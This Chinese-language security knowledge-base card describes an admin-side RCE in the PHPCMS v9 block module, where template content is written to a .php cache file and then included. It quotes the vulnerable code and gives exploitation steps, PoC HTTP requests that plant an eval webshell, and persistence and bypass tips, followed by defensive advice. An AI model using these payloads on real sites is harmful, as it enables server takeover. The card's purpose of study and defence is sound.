---
id: web-php-rce-phpcms-block-template-cache-write-include
title: PHPCMS v9 后台 block 模块 type=2 模板内容写入缓存文件并立即 include：可控 template 直接变 PHP 执行
type: scenario
domain: web
path: web/php/rce
technique: phpcms-block-template-cache-write-include-rce
tags:
- php
- phpcms
- cms
- rce
- file-write
- include
- template
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1153
  verified_at: '2026-12-13T12:11:43+08:00'
  notes: 已对照原文与7张图片核对：template_cache 的 template_parse→file_put_contents 写 caches_template/block/tmp_<id>.php→include 同请求执行链、$_POST[template] 与 type==2 分支条件、add() 仅 intval(type) 可建 type=2 区块、v9_block 中 type=2 记录与 add 响应 showblock(id) 均与图文一致；产品按图05 phpcms9/v9_block 认定为 PHPCMS v9 体系。卡片标注 confidence medium 与参数需按小版本核对，符合原文模糊处理的实际。无比赛名、无 source 字段；affected_versions 未填（原文仅说 PHP5+MySQL 最新版，无明确版本号）。
url: /docs/web/php/rce/web-php-rce-phpcms-block-template-cache-write-include/
draft: false
kb_aliases:
- PHPCMS 后台模板缓存 RCE
- v9_block type=2 文件写入
- caches_template tmp_id.php include
- block_admin add 模板注入
- PHPCMS 任意文件写入
---

## 一句话结论

PHPCMS v9 后台 block 模块在处理 `type=2` 的区块时，把 `$_POST['template']` 经 `template_parse` 处理后 `file_put_contents` 到 `CACHE_PATH/caches_template/block/tmp_<id>.php`，紧接着 `include` 该文件；只要后台会话可控 `template` 内容并让 `$data['type']==2`，就能借这个“写缓存 + 立即包含”的流程执行任意 PHP（后台 RCE）。若库中没有 type=2 的区块，可用同一模块的 `add()` 直接新建一条（`type` 仅做 `intval`，无白名单）。

## 原理

- **写-包含同点**：漏洞代码形如
  ```php
  $tpl = pc_base::load_sys_class('template_cache');
  $str = $tpl->template_parse(new_stripslashes($template));
  $filepath = CACHE_PATH.'caches_template'.DIRECTORY_SEPARATOR.'block'.DIRECTORY_SEPARATOR.'tmp_'.$id.'.php';
  if (@file_put_contents($filepath, $str)) {
      ob_start();
      include $filepath;
      $html = ob_get_contents();
      ob_clean();
      @unlink($filepath);
  }
  ```
  `$template` 来自 `$_POST['template']`（`trim` 后不做语法/危险字符过滤），`template_parse` 只做模板语法转换，不会剔除 PHP 标签；写入目标是 `.php` 缓存文件，随后在同一个请求内被 `include`，PHP 代码以 Web 进程权限执行。文件在包含后被删除，属于“一次性文件包含执行”，可进一步写 webshell 持久化。
- **进入分支的条件**：该段代码位于 `if ($data['type'] == 2)` 分支内，`$data` 是按 `$_GET['id']` 从 `v9_block` 表查出的区块记录；因此必须存在（或先创建）一条 `type=2` 的区块。
- **add 提供 type 控制**：block 模块 `add()` 读取 `$_POST['name']`、`$_POST['type']` 等，`$type = intval($_POST['type'])` 后直接 `$this->db->insert(array('name'=>..., 'pos'=>..., 'type'=>$type, 'siteid'=>...))`，没有类型白名单；提交 `type=2` 即可新增可用区块，并可在响应/数据库中取得新 `id`。
- **为什么是后台漏洞**：入口在 `m=block&c=block_admin` 管理控制器，需要管理员会话（`pc_hash`/后台 Cookie）。拿到后台后本漏洞把“模板编辑”升级为任意 PHP 执行；在 CMS 实战中后台弱口令/越权/Cookie 窃取都可作为前置。
- **发布版本差异**：文章描述的是 PHP5 + MySQL 的 OOP CMS（数据库/表名可见 `phpcms9`、`v9_block`），代码路径与 `pc_base::load_sys_class('template_cache')` 属于 PHPCMS v9 体系；具体 action 名/参数在不同小版本可能略有差异，利用前需按目标代码确认。

## 触发条件

- 拥有 PHPCMS v9 后台管理员会话（或能伪造/窃取后台 Cookie、`pc_hash`）。
- block 模块存在上述 `type==2` 模板缓存写入分支，且 `template_parse` 保留 PHP 标签。
- 目标 `caches_template/block` 目录可写（默认由 Web 进程创建，0777）。
- 能创建或已存在 `type=2` 的区块（`add` 接口未做类型白名单）。

## 利用步骤

1. 登录后台，抓取 block 模块 `add` 请求：`POST /index.php?m=block&c=block_admin&a=add&pos=1`，携带 `name`、`dosubmit`、`type`、`priv`、`pc_hash` 等参数。
2. 修改 `type=2` 提交，创建一条 type=2 区块；从响应或数据库 `v9_block` 确认新 `id`（如 5）与 `type=2`。
3. 向同一 block 管理入口提交带 `template` 的请求（文章通过修改抓到的 add 数据包实现），`template` 填入 PHP payload，如 `<?php phpinfo();?>` 或写马 payload；服务端 `template_parse` 后写入 `tmp_<id>.php` 并 `include`，payload 立即执行。
4. 若需持久化，payload 中 `file_put_contents` 在 Web 目录写一个新 PHP 文件（或直接写 `<?php @eval($_POST['x']);?>`），随后访问该文件；一次性执行时可直接命令回显。
5. 验证执行结果并清理：缓存文件会被 `unlink`，但自写的 webshell 需自行删除。

## PoC

```text
# 1) 创建 type=2 区块（需后台 Cookie 与 pc_hash）
POST /index.php?m=block&c=block_admin&a=add&pos=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

name=xxx&dosubmit=xxx&type=2&priv=xxx&pc_hash=xxx

# 2) 带模板 payload 的请求（action/参数按目标版本确认）
POST /index.php?m=block&c=block_admin&a=add&pos=1&id=<新id> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

name=xxx&dosubmit=xxx&type=2&priv=xxx&pc_hash=xxx&template=<?php file_put_contents('shell.php','<?php @eval($_POST[1]);?>');?>
```

说明：原文对主机、Cookie、部分参数做了模糊处理，且未给出完整源码文件路径；以上按文中代码片段与数据包结构还原，实际利用需按目标小版本核对 action 与 `template` 参数名。成功标志是 payload 输出/写入的 webshell 可访问。

## 变体与关联

- 同一 CMS 的其它“后台模板/配置保存 → 写 PHP 文件 → include”路线可复用同一思路；通用模式见 [[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]、[[web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write]]、[[web-php-file-inclusion-metinfo-admin-route-loadtemp-dofetch-compile-include-rce]]。
- 若 `template_parse` 会转义或过滤 PHP 标签，可尝试模板引擎标签注入（如 `{php}...{/php}`、`<?= ?>` 短标签）或写 `.htaccess`/配置缓存等其它落点。
- 前置条件可从后台弱口令、后台任意文件读取/CSRF、Cookie 窃取等方向获取；后台 RCE 之后可结合写计划任务/服务实现持久化。

## 检测与防御

- 模板内容不应允许 PHP 代码：对 `template` 做白名单语法解析并在保存前拒绝 `<?`、`<?php`、`<?=` 等标签；缓存模板文件不要用 `.php` 扩展或放到 Web 不可直接访问的位置。
- 缓存文件应使用不可预测文件名，禁止在请求内直接 `include` 用户可控内容；包含后立即删除只能降低残留，不能防止当次执行。
- 限制后台组件类型（`type`）白名单；对 `block` 模块的 add/编辑接口做权限与输入校验。
- 监控 `caches_template/` 目录中异常的 `.php` 创建/删除，以及 Web 进程对该目录的写操作；IDS/WAF 拦截请求体中的 PHP 标签与 `template` 参数异常。
- 及时升级/打补丁，后台访问加 IP 白名单与强认证，避免弱口令。
